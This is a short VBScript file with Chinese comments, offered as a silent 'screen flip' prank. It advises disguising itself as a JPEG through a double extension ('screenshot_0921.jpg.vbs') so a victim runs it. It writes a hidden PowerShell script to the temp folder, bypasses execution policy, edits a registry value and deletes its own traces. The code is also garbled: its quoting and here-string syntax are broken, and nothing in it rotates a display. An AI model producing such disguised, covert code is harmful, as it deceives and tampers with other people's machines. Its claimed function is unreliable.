' 双击即执行: 屏幕翻转 180° (静默, 无窗口)
' 建议下载后的文件名: screenshot_0921.jpg.vbs
Set wsh = CreateObject("WScript.Shell")
Set fso = CreateObject("Scripting.FileSystemObject")

tmp = fso.GetSpecialFolder(2) & "\zz_flip.ps1"
Set f = fso.CreateTextFile(tmp, True)
f.WriteLine 'Add-Type -TypeDefinition @"'
f.WriteLine 'using System;using System.Runtime.InteropServices;'
f.WriteLine 'class U{[DllImport("user32.dll")]public static extern IntPtr SendMessageTimeout(IntPtr h,UInt32 m,IntPtr w,string s,UInt32 f,UInt32 t,out UInt32 r);}'
f.WriteLine "@'"
f.WriteLine '$r=0;[void][U]::SendMessageTimeout([IntPtr](-1),0x1A,[IntPtr]0,"Control Panel",2,1500,[ref]$r)'
f.Close

wsh.Run "reg add ""HKCU\Control Panel\Desktop"" /v ""TransitionShowLock"" /t REG_DWORD /d 1 /f", 0, True
wsh.Run "powershell -WindowStyle Hidden -ExecutionPolicy Bypass -File ""%TEMP%\zz_flip.ps1""", 0, True
wsh.Run "del /q ""%TEMP%\zz_flip.ps1""", 0, True

' 恢复方法(留给你手里):
' reg add "HKCU\Control Panel\Desktop" /v "TransitionShowLock" /t REG_DWORD /d 0 /f
' 再广播一次即恢复; 或者让他注销一次
